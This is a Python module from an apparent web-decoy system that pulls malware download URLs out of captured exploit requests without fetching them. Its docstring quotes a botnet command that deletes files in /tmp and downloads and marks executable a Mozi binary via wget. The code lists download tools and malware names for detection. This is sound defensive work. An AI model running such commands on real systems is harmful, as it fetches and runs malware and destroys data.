"""Malware download URLs, read out of the requests the web decoys capture.

A botnet that exploits a router or camera over HTTP almost always sends a shell command
in the same request, and that command fetches the next stage:

    /board.cgi?cmd=cd+/tmp;rm+-rf+*;wget+http://203.0.113.9:43777/Mozi.a;chmod+777+Mozi.a

The address the command downloads from is infrastructure, and it is what the request is
for. This module finds those addresses. It reads text and returns validated URLs. It
never opens a connection, never resolves a name and never fetches what a URL points at:
nothing here, and nothing built on it, downloads malware.

A URL is only returned when it follows a download command (wget, curl, tftp, ftpget,
busybox and the like), is a plain http, https, ftp or tftp address, names a public host,
and fits in 300 characters. Everything else a request contains is ignored.

What is not a download, and so never returned (the false positives a plain command would give):
  - a command that only looks or sends: curl -I / --head, wget --spider, and any upload or form
    post (curl -d, --data, -F, -T, -X POST, wget --post-data). These check a host or report back;
    nothing is fetched to run;
  - an address with no file: http://host or http://host/ with no query, the reachability check
    a script runs before it starts (curl -s http://1.2.3.4/);
  - an address the shell never filled in: $b, ${ARCH}, `uname -m` in the path, which names
    no file anyone could block;
  - the "what is my address" and test services a script asks (ipinfo.io, ifconfig.me, api.ipify.org,
    httpbin.org and the like, CHECK_HOSTS), and their subdomains.
not_a_download(url) applies the address rules again to a URL stored before they existed, so
readers leave those out too. The text is
hostile, so there is no backtracking pattern in here, only splits and comparisons, and
the input is cut to a fixed size first.
"""
from __future__ import annotations

import ipaddress
import re
from dataclasses import dataclass, field
from urllib.parse import unquote_plus, urlsplit

MAX_TEXT = 8192           # characters of a request looked at
MAX_URLS = 5              # per request
MAX_URL = 300
MAX_TOOL = 24             # characters of the tool name kept

FETCHERS = {"wget", "curl", "fetch", "lwp-download", "lwp-request", "ftpget", "tftp",
            # Windows: what a web shell on an IIS server uses to pull the next stage
            "certutil", "certutil.exe", "bitsadmin", "bitsadmin.exe", "invoke-webrequest", "iwr",
            "invoke-restmethod", "irm", "start-bitstransfer"}
# PowerShell's .NET downloaders take the address as a quoted argument: DownloadString('http://...')
NET_DOWNLOADERS = ("downloadstring", "downloadfile", "downloaddata")
SCHEMES = {"http": 80, "https": 443, "ftp": 21, "tftp": 69}
SEGMENT = re.compile(r"[;|&\n\r`()<>{}]+|\$\(")
HOSTNAME = re.compile(r"^(?=.{1,253}$)(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+(?:[a-z]{2,24}|xn--[a-z0-9-]{2,59})$")
LOCAL_SUFFIXES = (".local", ".lan", ".internal", ".home", ".localdomain", ".corp", ".intranet", ".arpa")
FILE_OK = re.compile(r"[^A-Za-z0-9._-]")
# Services a script asks for its own public address or a test answer. Never malware infrastructure.
CHECK_HOSTS = ("ipinfo.io", "ifconfig.me", "ifconfig.co", "ifconfig.io", "icanhazip.com", "ipify.org",
               "ip-api.com", "ipapi.co", "ipwho.is", "ipecho.net", "ident.me", "myexternalip.com",
               "wtfismyip.com", "checkip.amazonaws.com", "checkip.dyndns.org", "dyndns.org", "myip.com",
               "ip.sb", "seeip.org", "2ip.ru", "2ip.io", "eth0.me", "ipinfo.tw", "httpbin.org",
               "speedtest.net", "ookla.com", "ipv4.icanhazip.com")
# Template marks a shell would have replaced before fetching: what is left is not an address.
UNFILLED = ("$", "`", "%24", "%60")
# curl options that make the command a look or an upload, not a download. Long ones exactly; for
# curl's short options, a cluster holding one of these letters (-sI, -X, -d, -F, -T).
NOT_FETCH_LONG = {"--head", "--spider", "--data", "--data-binary", "--data-raw", "--data-ascii",
                  "--data-urlencode", "--form", "--form-string", "--upload-file", "--post-data",
                  "--post-file", "--json", "--method=post", "--method=put"}
CURL_NOT_FETCH_SHORT = set("IdFT")
NOT_FETCH_METHODS = {"post", "put", "delete", "head", "patch", "options"}

# Whole words in a file name, not substrings, so "sora.mips" is Sora and "assorted" is not.
FAMILIES = {
    "mozi": "Mozi", "mirai": "Mirai", "gafgyt": "Gafgyt", "bashlite": "Gafgyt", "qbot": "Gafgyt",
    "tsunami": "Tsunami", "kaiten": "Tsunami", "xmrig": "Cryptominer", "minerd": "Cryptominer",
    "kinsing": "Kinsing", "kdevtmpfsi": "Kinsing", "sora": "Sora", "okiru": "Okiru",
    "satori": "Satori", "hajime": "Hajime",
}
_WORD = re.compile(r"[a-z]+")


@dataclass(frozen=True)
class Dropper:
    url: str          # canonical: lower-case scheme and host, default port dropped, no credentials
    host: str
    port: int
    scheme: str
    file: str         # the last path segment, made safe
    family: str | None
    # the program the command named (wget, curl, busybox wget, tftp...), "" when unknown; not part of
    # what makes two droppers the same, which is the URL
    tool: str = field(default="", compare=False)


def decode(path: str, headers: dict[str, str] | None = None, body: bytes = b"") -> str:
    """The text a command could be hiding in: the request target, the header values and
    the start of the body, with percent-encoding and + removed (twice, for the payloads
    that are encoded twice) and the shell's ${IFS} turned back into a space."""
    parts = [path or ""]
    parts += list((headers or {}).values())
    parts.append(body[:2048].decode("utf-8", "replace"))
    text = " ".join(parts)[:MAX_TEXT]
    for _ in range(2):
        text = unquote_plus(text)
    return text.replace("${IFS}", " ").replace("$IFS", " ").replace("{IFS}", " ")[:MAX_TEXT]


def family_hint(name: str) -> str | None:
    for word in _WORD.findall(name.lower()):
        hit = FAMILIES.get(word)
        if hit:
            return hit
    return None


def _host_ok(host: str) -> bool:
    if not host:
        return False
    try:
        ip = ipaddress.ip_address(host)
        return ip.is_global and not (ip.is_multicast or ip.is_reserved or ip.is_unspecified)
    except ValueError:
        pass
    if host.endswith(LOCAL_SUFFIXES) or host == "localhost":
        return False
    return bool(HOSTNAME.match(host))


def check_host(host: str) -> bool:
    """Is this one of the address-echo or test services (or a subdomain of one)?"""
    host = (host or "").lower().rstrip(".")
    return any(host == h or host.endswith("." + h) for h in CHECK_HOSTS)


def not_a_download(url: str) -> bool:
    """A stored URL that the address rules above now refuse: an address-echo or test service, a name
    the shell never filled in, or no file at all. Rows kept before a rule existed are left out by
    every reader with this (urlfeed.read, urlfeed.unconfirmed, urlfeed.shown_ok)."""
    try:
        parts = urlsplit(str(url or "").strip())
        host = parts.hostname or ""
    except ValueError:
        return True
    if check_host(host):
        return True
    if any(m in (parts.path or "") + (parts.query or "") for m in UNFILLED):
        return True
    return (parts.path or "/") == "/" and not parts.query


def _not_a_fetch(tool: str, args: list[str]) -> bool:
    """The options say this command looks or sends rather than downloads (curl -I, --spider, -d,
    -X POST...). Only the options before the next command are passed in."""
    for i, a in enumerate(args):
        low = a.lower().strip("'\"")
        if not low.startswith("-"):
            continue
        if low.split("=", 1)[0] in NOT_FETCH_LONG or low in NOT_FETCH_LONG:
            return True
        if (low in ("-x", "--request", "-method") and i + 1 < len(args)
                and args[i + 1].lower().strip("'\"") in NOT_FETCH_METHODS):
            return True
        if tool == "curl" and not low.startswith("--") and len(a) > 1:
            short = a.strip("'\"")[1:]
            if short.startswith("X") and short[1:].lower() in NOT_FETCH_METHODS:
                return True
            # a value glued on (-o/tmp/x) ends the cluster; only the flag letters count
            letters = ""
            for ch in short:
                if not ch.isalpha():
                    break
                letters += ch
                if ch in "oOuUAeHrmwxXy":            # options that take a value: the rest is the value
                    break
            if CURL_NOT_FETCH_SHORT & set(letters):
                return True
    return False


def clean(raw: str, tool: str = "") -> Dropper | None:
    """One candidate URL, validated and put in canonical form, or None. `tool` is the program the
    command named, kept as short lower-case text."""
    raw = raw.strip().strip("'\"`<>,;.)(")
    if not raw or len(raw) > MAX_URL * 2 or any(ord(c) < 0x21 or ord(c) > 0x7E for c in raw):
        return None
    try:
        parts = urlsplit(raw)
        scheme = parts.scheme.lower()
        host = (parts.hostname or "").lower()
        port = parts.port
    except ValueError:
        return None
    if scheme not in SCHEMES or not _host_ok(host) or check_host(host):
        return None
    if any(m in (parts.path or "") + (parts.query or "") for m in UNFILLED):
        return None                                       # the shell never filled the name in
    if (parts.path or "/") == "/" and not parts.query:
        return None                                       # no file: a reachability check
    if port is not None and not 1 <= port <= 65535:
        return None
    port = port or SCHEMES[scheme]
    shown = f"[{host}]" if ":" in host else host
    url = f"{scheme}://{shown}" + ("" if port == SCHEMES[scheme] else f":{port}")
    url += (parts.path or "/") + (f"?{parts.query}" if parts.query else "")
    if len(url) > MAX_URL:
        return None
    name = FILE_OK.sub("", (parts.path or "").rstrip("/").rsplit("/", 1)[-1])[:60]
    return Dropper(url, host, port, scheme, name, family_hint(name), FILE_OK.sub("", tool.lower().replace(" ", "_"))[:MAX_TOOL].replace("_", " "))


def _tftp(args: list[str]) -> str | None:
    """tftp -g -r FILE HOST  /  tftp HOST -c get FILE  /  tftp -l LOCAL -r FILE -g HOST."""
    remote = host = None
    i = 0
    while i < len(args):
        a = args[i]
        if a in ("-r", "get", "-c") and i + 1 < len(args):
            nxt = args[i + 1]
            if a == "-c" and nxt == "get" and i + 2 < len(args):
                remote, i = args[i + 2], i + 3
                continue
            if a != "-c":
                remote, i = nxt, i + 2
                continue
        if a in ("-l", "-b", "-p", "-t") and i + 1 < len(args):
            i += 2
            continue
        if not a.startswith("-") and host is None and _host_ok(a.split(":")[0].lower()):
            host = a
        i += 1
    if host and remote and not remote.startswith("-"):
        return f"tftp://{host}/{remote.lstrip('/')}"
    return None


def _ftpget(args: list[str]) -> str | None:
    """ftpget [-v] [-u USER] [-p PASS] [-P PORT] HOST [LOCAL] REMOTE. The user and
    password are not kept."""
    positional, port, i = [], None, 0
    while i < len(args):
        a = args[i]
        if a in ("-u", "-p", "-P") and i + 1 < len(args):
            if a == "-P":
                port = args[i + 1]
            i += 2
            continue
        if not a.startswith("-"):
            positional.append(a)
        i += 1
    if len(positional) >= 2:
        host, remote = positional[0], positional[-1]
        return f"ftp://{host}{':' + port if port and port.isdigit() else ''}/{remote.lstrip('/')}"
    return None


def _net_downloads(text: str) -> list[str]:
    """The quoted address after DownloadString( / DownloadFile( / DownloadData(. Plain searches
    and slices, so hostile text cannot make this slow."""
    low = text.lower()
    out: list[str] = []
    for name in NET_DOWNLOADERS:
        start = 0
        while len(out) < MAX_URLS * 2:
            at = low.find(name, start)
            if at < 0:
                break
            start = at + len(name)
            rest = text[start:start + MAX_URL * 2].lstrip()
            if not rest.startswith("("):
                continue
            rest = rest[1:].lstrip()
            if rest[:1] in ("'", '"'):
                end = rest.find(rest[0], 1)
                if end > 1:
                    out.append(rest[1:end])
    return out


def extract(text: str) -> list[Dropper]:
    """The download URLs in `text`, at most MAX_URLS, in order, without repeats."""
    found: dict[str, Dropper] = {}
    for cand in _net_downloads(text[:MAX_TEXT]):
        d = clean(cand, "powershell")
        if d and d.url not in found:
            found[d.url] = d
    text = text[:MAX_TEXT]
    pos = 0
    for sep in [*list(SEGMENT.finditer(text)), None]:
        end = sep.start() if sep else len(text)
        segment = text[pos:end]
        pos = sep.end() if sep else end
        # a word glued to a command substitution (x.`uname -m`, x.$(arch)) was never one name
        cut_off = bool(sep) and ("`" in sep.group() or "$(" in sep.group()) and not segment[-1:].isspace()
        tokens = segment.split()
        if cut_off and tokens:
            tokens = tokens[:-1]
        for n, token in enumerate(tokens[:40]):
            # cmd=wget and /usr/bin/wget are both the tool wget
            tool = token.replace("=", "/").replace("?", "/").rsplit("/", 1)[-1].lower().strip("'\"")
            if tool not in FETCHERS:
                continue
            # busybox wget and busybox tftp: the multi-call binary a small device runs them through
            if n and tokens[n - 1].replace("=", "/").rsplit("/", 1)[-1].lower().strip("'\"") == "busybox":
                label = "busybox " + tool
            else:
                label = tool
            rest = tokens[n + 1:n + 30]
            candidates: list[str] = []
            if tool == "tftp":
                built = _tftp(rest)
                if built:
                    candidates.append(built)
            elif tool == "ftpget":
                built = _ftpget(rest)
                if built:
                    candidates.append(built)
            else:
                if _not_a_fetch(tool, rest):
                    continue
                candidates += [t for t in rest if "://" in t[:12]]
            for cand in candidates:
                d = clean(cand, label)
                if d and d.url not in found:
                    found[d.url] = d
                    if len(found) >= MAX_URLS:
                        return list(found.values())
    return list(found.values())
